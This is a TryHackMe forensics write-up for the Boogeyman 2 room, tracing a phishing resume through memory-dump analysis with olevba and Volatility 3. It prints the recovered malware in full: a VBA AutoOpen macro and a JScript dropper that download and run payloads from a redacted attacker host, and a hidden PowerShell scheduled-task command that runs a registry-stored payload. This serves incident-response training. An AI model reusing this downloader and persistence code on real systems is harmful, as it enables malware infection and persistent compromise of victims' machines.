# Boogeyman 2 | TryHackMe Writeup

- **Author:** [n1cebot](https://github.com/n1cebot)
- **Platform:** TryHackMe
- **Difficulty:** Medium
- **OS:** Windows
- **Room:** [Boogeyman 2](https://tryhackme.com/room/boogeyman2)
- **Category:** Phishing Analysis, Endpoint Forensics
- **Tools:** Volatility 3, olevba, strings

## Scenario

> After having a severe attack from the Boogeyman, Quick Logistics LLC improved its security defences. However, the Boogeyman returns with new and improved tactics, techniques and procedures.
>
> In this room, you will be tasked to analyse the new tactics, techniques, and procedures (TTPs) of the threat group named Boogeyman.
>
> Maxine, a Human Resource Specialist working for Quick Logistics LLC, received an application from one of the open positions in the company. Unbeknownst to her, the attached resume was malicious and compromised her workstation.
>
> The security team was able to flag some suspicious commands executed on the workstation of Maxine, which prompted the investigation. Given this, you are tasked to analyse and assess the impact of the compromise.

This is the second room in the Boogeyman series. This time I had a phishing email with a malicious Word document and a memory dump of the victim's workstation, so most of the investigation was memory forensics with Volatility 3.

## Questions

- **Q1.** What email was used to send the phishing email?
- **Q2.** What is the email of the victim employee?
- **Q3.** What is the name of the attached malicious document?
- **Q4.** What is the MD5 hash of the malicious attachment?
- **Q5.** What URL is used to download the stage 2 payload based on the document's macro?
- **Q6.** What is the name of the process that executed the newly downloaded stage 2 payload?
- **Q7.** What is the full file path of the malicious stage 2 payload?
- **Q8.** What is the PID of the process that executed the stage 2 payload?
- **Q9.** What is the parent PID of the process that executed the stage 2 payload?
- **Q10.** What URL is used to download the malicious binary executed by the stage 2 payload?
- **Q11.** What is the PID of the malicious process used to establish the C2 connection?
- **Q12.** What is the full file path of the malicious process used to establish the C2 connection?
- **Q13.** What is the IP address and port of the C2 connection initiated by the malicious binary?
- **Q14.** What is the full file path of the malicious email attachment based on the memory dump?
- **Q15.** The attacker implanted a scheduled task right after establishing the c2 callback. What is the full command used by the attacker to maintain persistent access?

## Artefacts

The room gives two files in `~/Desktop/Artefacts`: a copy of the phishing email and a memory dump of Maxine's workstation (`WKSTN-2961`).

```bash
ubuntu@tryhackme:~/Desktop/Artefacts$ ls -la
total 1024028
drwxrwxr-x 2 ubuntu ubuntu       4096 Aug 21  2023  .
drwxr-xr-x 3 ubuntu ubuntu       4096 Aug 21  2023  ..
-rw-r--r-- 1 ubuntu ubuntu     104938 Aug 21  2023 'Resume - Application for Junior IT Analyst Role.eml'
-rw-rw-r-- 1 ubuntu ubuntu 1048485888 Aug 21  2023  WKSTN-2961.raw
```

## Phishing Email

I started by opening the `.eml` file in Evolution (the email client on the VM) to see who sent it, who received it and what was attached.

![Phishing email opened in the email client](images/phishing-email-opened.png)

The email was sent on 20 Aug 2023 from `[REDACTED]` (Q1) to Maxine's work address, `[REDACTED]` (Q2). It looks like a normal job application: the subject is "Resume - Application for Junior IT Analyst Role", there's a generic cover letter signed "Wesley Taylor" and one Word document attached, `[REDACTED]` (Q3).

I saved the attachment from the email client to the Artefacts folder and got its hash with `md5sum`:

```bash
ubuntu@tryhackme:~/Desktop/Artefacts$ md5sum [REDACTED]
[REDACTED]  [REDACTED]
```

The MD5 hash of the attachment is `[REDACTED]` (Q4).

## Stage 1: Macro in the Word Document

To see what the document does without opening it in Word, I used `olevba` from oletools. It extracts VBA macros from Office files and flags suspicious keywords.

```bash
ubuntu@tryhackme:~/Desktop/Artefacts$ olevba [REDACTED]
olevba 0.60.1 on Python 3.8.10 - http://decalage.info/python/oletools
===============================================================================
FILE: [REDACTED]
Type: OLE
-------------------------------------------------------------------------------
VBA MACRO ThisDocument.cls
in file: [REDACTED] - OLE stream: 'Macros/VBA/ThisDocument'
- - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - -
(empty macro)
-------------------------------------------------------------------------------
VBA MACRO NewMacros.bas
in file: [REDACTED] - OLE stream: 'Macros/VBA/NewMacros'
- - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - -
Sub AutoOpen()

spath = "C:\ProgramData\"
Dim xHttp: Set xHttp = CreateObject("Microsoft.XMLHTTP")
Dim bStrm: Set bStrm = CreateObject("Adodb.Stream")
xHttp.Open "GET", "https://[REDACTED]/aa2a9c53cbb80416d3b47d85538d9971/update.png", False
xHttp.Send
With bStrm
    .Type = 1
    .Open
    .write xHttp.responseBody
    .savetofile spath & "\[REDACTED]", 2
End With

Set shell_object = CreateObject("WScript.Shell")
shell_object.Exec ("[REDACTED] C:\ProgramData\[REDACTED]")

End Sub
+----------+--------------------+---------------------------------------------+
|Type      |Keyword             |Description                                  |
+----------+--------------------+---------------------------------------------+
|AutoExec  |AutoOpen            |Runs when the Word document is opened        |
[snip]
|IOC       |https://[REDACTED]  |URL                                          |
|          |[REDACTED]/aa2a9c   |                                             |
|          |53cbb80416d3b47d8553|                                             |
|          |8d9971/update.png   |                                             |
|IOC       |[REDACTED]          |Executable file name                         |
|IOC       |[REDACTED]          |Executable file name                         |
+----------+--------------------+---------------------------------------------+
```

`ThisDocument.cls` is empty, so everything is in `NewMacros.bas`. `AutoOpen()` runs automatically when the document is opened, and the macro is short enough to just read it line by line:

- `Microsoft.XMLHTTP` sends a GET request for `update.png` on the attacker's server,
- `Adodb.Stream` writes the response to `C:\ProgramData\` with a `.js` name (the `2` in `savetofile` means overwrite if the file exists),
- `WScript.Shell` runs the saved file with `Exec`.

So the stage 2 payload is downloaded from `[REDACTED]` (Q5) and saved as `[REDACTED]` (Q7), which is `spath` plus the file name from `savetofile`. The macro runs it with `[REDACTED]` (Q6). The file is requested as `.png` but saved as `.js`, so I assumed stage 2 was actually a JScript file and not an image.

## Process Tree

Next I moved to the memory dump. I wanted to check if the macro really ran on the workstation, so I used Volatility 3 with `windows.pstree`, which shows every process with its parent. The full output is long, so below is only the start and the branch of Maxine's session.

```bash
ubuntu@tryhackme:~/Desktop/Artefacts$ vol -f WKSTN-2961.raw windows.pstree
Volatility 3 Framework 2.5.0
Progress:  100.00		PDB scanning finished                        
PID	PPID	ImageFileName	Offset(V)	Threads	Handles	SessionId	Wow64	CreateTime	ExitTime

4	0	System	0xe58f7e675080	168	-	N/A	False	2023-08-21 13:45:50.000000 	N/A
[snip]
* 3948	4320	userinit.exe	0xe58f87788080	0	-	3	False	2023-08-21 14:06:33.000000 	2023-08-21 14:07:00.000000 
** 596	3948	explorer.exe	0xe58f87e31080	46	-	3	False	2023-08-21 14:06:34.000000 	N/A
*** 1440	596	OUTLOOK.EXE	0xe58f87c8a080	22	-	3	False	2023-08-21 14:09:04.000000 	N/A
**** [REDACTED]	1440	WINWORD.EXE	0xe58f81150080	18	-	3	False	2023-08-21 14:12:31.000000 	N/A
***** 4336	[REDACTED]	WINWORD.EXE	0xe58f87547080	0	-	3	False	2023-08-21 14:12:34.000000 	2023-08-21 14:12:45.000000 
***** [REDACTED]	[REDACTED]	[REDACTED]	0xe58f864ca0c0	6	-	3	False	2023-08-21 14:12:47.000000 	N/A
****** [REDACTED]	[REDACTED]	[REDACTED]	0xe58f87ac0080	18	-	3	False	2023-08-21 14:12:48.000000 	N/A
******* 4464	[REDACTED]	conhost.exe	0xe58f84bd1080	5	-	3	False	2023-08-21 14:14:03.000000 	N/A
*** 6132	596	msedge.exe	0xe58f876d7080	0	-	3	False	2023-08-21 14:06:51.000000 	2023-08-21 14:06:56.000000 
*** 6932	596	cmd.exe	0xe58f87c230c0	1	-	3	False	2023-08-21 14:09:01.000000 	N/A
**** 6332	6932	DumpIt.exe	0xe58f87a870c0	3	-	3	True	2023-08-21 14:14:25.000000 	N/A
**** 6052	6932	conhost.exe	0xe58f87677080	4	-	3	False	2023-08-21 14:09:01.000000 	N/A
```

In the results I easily found the process that ran the stage 2 payload. Its PID is `[REDACTED]` (Q8), and its parent is `WINWORD.EXE` with PID `[REDACTED]` (Q9). Word itself was started by `OUTLOOK.EXE` (PID 1440), so Maxine opened the attachment straight from Outlook, the macro ran and Word started the script.

## Stage 2: JavaScript Recovered from Memory

To see what stage 2 does, I needed the JavaScript file itself. `windows.dumpfiles` can extract files from the dump, but it needs the address of the file object. So first I ran `windows.filescan`, which lists file objects found in memory with their virtual addresses, and filtered for `update`, because that's the name the macro used.

```bash
ubuntu@tryhackme:~/Desktop/Artefacts$ vol -f WKSTN-2961.raw windows.filescan | grep -i 'update'
0xe58f81036ea0.0\ProgramData\Microsoft\Windows Defender\Definition Updates\{C3C30F79-EB4B-4A24-B76B-7950F59F6BD2}\mpasdlta.vdm  216
0xe58f8103fe60  \ProgramData\Microsoft\Windows Defender\Definition Updates\{C3C30F79-EB4B-4A24-B76B-7950F59F6BD2}\mpavdlta.vdm  216
0xe58f810484c0  \ProgramData\USOShared\Logs\System\UpdateSessionOrchestration.4d2c40dc-ea2f-49fa-a806-5f6e3f5b23ba.1.etl  216
0xe58f810e3400  \ProgramData\Microsoft\Windows Defender\Definition Updates\{15DCDDB9-6D64-4FBF-B930-E29F3651153A}\mpavbase.vdm  216
0xe58f836edc60  \Users\maxine.beck\AppData\Local\Microsoft\Windows\INetCache\IE\GEX3PLZ6\update[1].png  216
0xe58f862d7bf0  \ProgramData\Microsoft\Windows Defender\Definition Updates\{C3C30F79-EB4B-4A24-B76B-7950F59F6BD2}\mpasdlta.vdm  216
0xe58f862e43f0  \ProgramData\Microsoft\Windows Defender\Definition Updates\{15DCDDB9-6D64-4FBF-B930-E29F3651153A}\mpasbase.vdm  216
0xe58f86474330  \Windows\System32\winevt\Logs\Microsoft-Windows-WindowsUpdateClient%4Operational.evtx   216
0xe58f88193410  \ProgramData\Microsoft\Windows Defender\Definition Updates\{C3C30F79-EB4B-4A24-B76B-7950F59F6BD2}\mpasdlta.vdm  216
0xe58f88194220  \ProgramData\Microsoft\Windows Defender\Definition Updates\{C3C30F79-EB4B-4A24-B76B-7950F59F6BD2}\mpavdlta.vdm  216
0xe58f881943b0  \ProgramData\Microsoft\Windows Defender\Definition Updates\{C3C30F79-EB4B-4A24-B76B-7950F59F6BD2}\mpavbase.vdm  216
0xe58f8928f8b0  \Users\maxine.beck\AppData\Local\Microsoft\Windows\INetCache\IE\FMJK14EZ\update[1].exe  216
0xe58f89291e30  \Windows\Tasks\[REDACTED]       216
0xe58f89293730  \Windows\Tasks\[REDACTED]       216
0xe58f89295990  \Windows\System32\Tasks\[REDACTED]      216
0xe58f89296c50  \Windows\Prefetch\[REDACTED]-F25601BD.pf        216
```

Besides the `.exe` in `\Windows\Tasks\` (a process with this name was the child of the stage 2 process in the process tree), there was `update[1].png` in the Internet Explorer cache folder (`INetCache\IE`). The file on the server was called `update.png`, so I decided to dump this file and check if it was the JavaScript I was looking for.

I used `windows.dumpfiles` with `--virtaddr` set to the address of `update[1].png` from the filescan output. `-o .` saves the result in the current directory.

```bash
ubuntu@tryhackme:~/Desktop/Artefacts$ vol -f WKSTN-2961.raw -o . windows.dumpfiles --virtaddr 0xe58f836edc60
Volatility 3 Framework 2.5.0
Progress:  100.00		PDB scanning finished                        
Cache	FileObject	FileName	Result

DataSectionObject	0xe58f836edc60	update[1].png	file.0xe58f836edc60.0xe58f87ddb320.DataSectionObject.update[1].png.dat
```

Then I printed the dumped file:

```bash
ubuntu@tryhackme:~/Desktop/Artefacts$ cat file.0xe58f836edc60.0xe58f87ddb320.DataSectionObject.update\[1\].png.dat
var Object = WScript.CreateObject('MSXML2.XMLHTTP');
var wshell = new ActiveXObject("WScript.Shell");

var location = "C:\\Windows\\Tasks\\";
var filename = "[REDACTED]";

var url = "https://[REDACTED]/aa2a9c53cbb80416d3b47d85538d9971/update.exe"
Object.Open('GET', url, false);
Object.Send();

if (Object.Status == 200)
{
 var Stream = WScript.CreateObject('ADODB.Stream');
 Stream.Open();
 Stream.Type = 1; // Stream type 1 to set binary stream
 Stream.Write(Object.ResponseBody);
 Stream.Position = 0;
 Stream.SaveToFile(location + filename, 2); // option 2 to force overwrite
 Stream.Close();
}

wshell.Run("cmd.exe /c reg.exe add \"HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Explorer\User Shell Folders\" /v C:\\Windows\\Tasks /f");


wshell.Run(location + filename);
WScript.Sleep(5*60*1000);
ubuntu@tryhackme:~/Desktop/Artefacts$
```

It really is JavaScript, so my assumption from the macro was right. The script:

- downloads `update.exe` from the same server,
- if the server answers with 200, saves it to `C:\Windows\Tasks\` under a different name (`location` + `filename`),
- uses `wshell.Run` to modify the registry (it adds a value named `C:\Windows\Tasks` to the `User Shell Folders` key),
- runs the downloaded binary and sleeps for 5 minutes.

So the malicious binary is downloaded from `[REDACTED]` (Q10).

## Command and Control

The JS saved the binary to `C:\Windows\Tasks\` and started it, so it was the next stage of the malware. To check its network activity I used `windows.netscan`, which lists TCP/UDP connections and sockets from memory with the owning PID and process name, and filtered for the binary's name.

```bash
ubuntu@tryhackme:~/Desktop/Artefacts$ vol -f WKSTN-2961.raw windows.netscan | grep '[REDACTED]'
0xe58f812ab6b0.0UDPv4   0.0.0.0 0DB scan*ing fin0shed           [REDACTED]    [REDACTED]     2023-08-21 14:12:48.000000
0xe58f84d95010  TCPv4   10.10.49.181    63299   [REDACTED]  [REDACTED]    CLOSED  [REDACTED]    [REDACTED]     2023-08-21 14:14:26.000000
0xe58f86455010  TCPv4   10.10.49.181    63350   [REDACTED]  [REDACTED]    CLOSED  [REDACTED]    [REDACTED]     2023-08-21 14:16:11.000000
0xe58f86b1b770  TCPv4   10.10.49.181    63331   [REDACTED]  [REDACTED]    CLOSED  [REDACTED]    [REDACTED]     2023-08-21 14:15:17.000000
0xe58f86b73010  TCPv4   10.10.49.181    63308   [REDACTED]  [REDACTED]    CLOSED  [REDACTED]    [REDACTED]     2023-08-21 14:14:39.000000
0xe58f86b9ebf0  TCPv4   10.10.49.181    63291   [REDACTED]  [REDACTED]    CLOSED  [REDACTED]    [REDACTED]     2023-08-21 14:14:13.000000
0xe58f8741ebf0  TCPv4   10.10.49.181    63348   [REDACTED]  [REDACTED]    CLOSED  [REDACTED]    [REDACTED]     2023-08-21 14:16:05.000000
0xe58f8760dbf0  TCPv4   10.10.49.181    63298   [REDACTED]  [REDACTED]    CLOSED  [REDACTED]    [REDACTED]     2023-08-21 14:14:24.000000
0xe58f8797fc40  UDPv4   0.0.0.0 0       *       0               [REDACTED]    [REDACTED]     2023-08-21 14:12:48.000000
0xe58f87980180  UDPv4   0.0.0.0 0       *       0               [REDACTED]    [REDACTED]     2023-08-21 14:12:48.000000
0xe58f87980180  UDPv6   ::      0       *       0               [REDACTED]    [REDACTED]     2023-08-21 14:12:48.000000
0xe58f87980570  UDPv4   0.0.0.0 0       *       0               [REDACTED]    [REDACTED]     2023-08-21 14:12:48.000000
0xe58f87980570  UDPv6   ::      0       *       0               [REDACTED]    [REDACTED]     2023-08-21 14:12:48.000000
0xe58f87e81bf0  TCPv4   10.10.49.181    63339   [REDACTED]  [REDACTED]    CLOSED  [REDACTED]    [REDACTED]     2023-08-21 14:15:40.000000
```

I immediately found multiple TCP connections from this process to the same external IP and port, between 14:14 and 14:16. All of them were already `CLOSED` at the time of the dump, but they were still in memory and they all go to `[REDACTED]` (Q13). Now I was sure this was the process used for the C2 connection, so I took its PID from the PID column: `[REDACTED]` (Q11). In the process tree this PID was the child of the stage 2 process, so the whole chain matches: macro -> JS -> binary.

For the full path of this binary I combined two things I already had. The filescan output showed it in `\Windows\Tasks\` (filescan paths have no drive letter), and the JS set `location` to `C:\\Windows\\Tasks\\` plus the file name. Together that gives `[REDACTED]` (Q12).

## Malicious Attachment in Memory

Q14 asks for the attachment path based on the memory dump, not on the email. I used `windows.filescan` again, this time filtering for `resume`.

```bash
ubuntu@tryhackme:~/Desktop/Artefacts$ vol -f WKSTN-2961.raw windows.filescan | grep -i 'resume'
0xe58f86465740.0\Users\maxine.beck\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook\[REDACTED]\[REDACTED] (002).doc        216
0xe58f878c1420  \Users\maxine.beck\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook\[REDACTED]\[REDACTED] (002).doc        216
```

Both file objects point to the same file in `INetCache\Content.Outlook\`, the folder where Outlook keeps attachments that the user opens. That matches the process tree, where Word was started by Outlook. The full path is `[REDACTED]` (Q14). The file name has ` (002)` added, so it's not exactly the same as the attachment name in the email.

## Persistence: Scheduled Task

In the filescan output for `update` I had also noticed a file in `\Windows\System32\Tasks\` at `0xe58f89295990`. Scheduled tasks are stored as XML files in that folder, so I dumped it the same way as the JS file.

```bash
ubuntu@tryhackme:~/Desktop/Artefacts$ vol -f WKSTN-2961.raw -o . windows.dumpfiles --virtaddr 0xe58f89295990
Volatility 3 Framework 2.5.0
Progress:  100.00		PDB scanning finished                        
Cache	FileObject	FileName	Result

DataSectionObject	0xe58f89295990	[REDACTED]	file.0xe58f89295990.0xe58f838dcbe0.DataSectionObject.[REDACTED].dat
```

```bash
ubuntu@tryhackme:~/Desktop/Artefacts$ cat file.0xe58f89295990.0xe58f838dcbe0.DataSectionObject.[REDACTED].dat
��<?xml version="1.0" encoding="UTF-16"?>
<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <RegistrationInfo>
    <Date>2023-08-21T15:14:03</Date>
    <Author>QUICKLOGISTICS\maxine.beck</Author>
    <URI>\[REDACTED]</URI>
  </RegistrationInfo>
  <Triggers>
    <CalendarTrigger>
      <StartBoundary>2023-08-21T09:00:00</StartBoundary>
      <Enabled>true</Enabled>
      <ScheduleByDay>
        <DaysInterval>1</DaysInterval>
      </ScheduleByDay>
    </CalendarTrigger>
  </Triggers>
  <Settings>
[snip]
  </Settings>
  <Actions Context="Author">
    <Exec>
      <Command>C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe</Command>
      <Arguments>-NonI -W hidden -c "IEX ([Text.Encoding]::UNICODE.GetString([Convert]::FromBase64String((gp HKCU:\Software\Microsoft\Windows\CurrentVersion [REDACTED]).[REDACTED])))"</Arguments>
    </Exec>
  </Actions>
  <Principals>
    <Principal id="Author">
      <UserId>QUICKLOGISTICS\maxine.beck</UserId>
      <LogonType>InteractiveToken</LogonType>
      <RunLevel>LeastPrivilege</RunLevel>
    </Principal>
  </Principals>
</Task>
```

The `<Actions>` section shows what the task runs: PowerShell with `-NonI` (non-interactive) and `-W hidden` (hidden window). It reads a value from `HKCU:\Software\Microsoft\Windows\CurrentVersion` with `gp` (`Get-ItemProperty`), decodes it from Base64 and runs it with `IEX`. So the payload is kept in the registry, not in a file on disk. The trigger runs it every day at 09:00 as `maxine.beck`.

The question asks for the full command the attacker used to create the task, though, and the XML only shows the result. I thought the command line could still be somewhere in memory as plain text, so I ran `strings` on the whole dump (`-a` makes it scan the whole file) and filtered for `schtasks` and the task name.

```bash
ubuntu@tryhackme:~/Desktop/Artefacts$ strings -a WKSTN-2961.raw | grep -i 'schtasks' | grep -i '[REDACTED]'
BkAGUAcgBzAC4AQQBkAGQAKAAiAEMAbwBvAGsAaQBlACIALAAiAGgAbABGAEsAcwBBAE8AagA9AFkAYgBNAEwANwAxAGsAUgBtAEsAZQBBADUAMAAzAE0AOABWAGoAcwA4AFcAOABXADQAZgBZAD0AIgApADsAJABkAGEAdABhAD0AJAB3AGMALgBEAG8AdwBuAGwAbwBhAGQARABhAHQAYQAoACQAcwBlAHIAKwAkAHQAKQA7ACQAaQB2AD0AJABkAGEAdABhAFsAMAAuAC4AMwBdADsAJABkAGEAdABhAD0AJABkAGEAdABhAFsANAAuAC4AJABkAGEAdABhAC4AbABlAG4AZwB0AGgAXQA7AC0AagBvAGkAbgBbAEMAaABhAHIAWwBdAF0AKAAmACAAJABSACAAJABkAGEAdABhACAAKAAkAEkAVgArACQASwApACkAfABJAEUAWAA=;schtasks /Create /F /SC DAILY /ST 09:00 /TN [REDACTED] /TR 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -NonI -W hidden -c \"IEX ([Text.Encoding]::UNICODE.GetString([Convert]::FromBase64String((gp HKCU:\Software\Microsoft\Windows\CurrentVersion [REDACTED]).[REDACTED])))\"';'Schtasks persistence established using listener http stored in HKCU:\Software\Microsoft\Windows\CurrentVersion\[REDACTED] with [REDACTED] daily trigger at 09:00.'
PS>ParameterBinding(Out-String): name="InputObject"; value="Schtasks persistence established using listener http stored in HKCU:\Software\Microsoft\Windows\CurrentVersion\[REDACTED] with [REDACTED] daily trigger at 09:00."
Schtasks persistence established using listener http stored in HKCU:\Software\Microsoft\Windows\CurrentVersion\[REDACTED] with [REDACTED] daily trigger at 09:00.
Schtasks persistence established using listener http stored in HKCU:\Software\Microsoft\Windows\CurrentVersion\[REDACTED] with [REDACTED] daily trigger at 09:00.
```

After a long Base64 string, separated by `;`, there's the whole `schtasks /Create` command: `[REDACTED]` (Q15). It creates a daily task starting at 09:00 (`/SC DAILY /ST 09:00`), `/F` overwrites the task if it already exists, and the action in `/TR` is the same PowerShell one-liner as in the XML. The lines below it are status messages saying the persistence was set up using a listener called `http`, with the payload stored in the registry.

## Timeline

Times from Volatility are in UTC. The email date comes from its header.

- **2023-08-20 18:19:20 (+0000)** - phishing email with the "resume" is sent to Maxine.
- **2023-08-21 14:09:04** - `OUTLOOK.EXE` starts.
- **14:12:31** - Outlook starts `WINWORD.EXE` and the attachment is opened.
- **14:12:47** - Word starts the process that runs the stage 2 JavaScript from `C:\ProgramData\`.
- **14:12:48** - the stage 2 process starts the binary from `C:\Windows\Tasks\`.
- **14:14:03** - a `conhost.exe` starts under the binary. The task XML says 15:14:03, exactly one hour later, so I guess it's the same moment in local time (I didn't check the timezone).
- **14:14:13 - 14:16:11** - TCP connections from the binary to the C2 server.
- **14:14:25** - `DumpIt.exe` starts (that's the tool used to make the memory dump).

## Lessons Learned

- `olevba` was enough to understand the first stage without opening the document in Word. The macro was short, so I could just read it line by line.
- The extension in a URL means nothing. `update.png` turned out to be JavaScript.
- `windows.filescan` + `windows.dumpfiles` is an easy way to get files out of a memory dump, especially when I already know part of the file name from earlier steps.
- If an artifact doesn't show what I need (the task XML had the action but not the `schtasks` command), `strings` + `grep` on the whole dump can still find it.
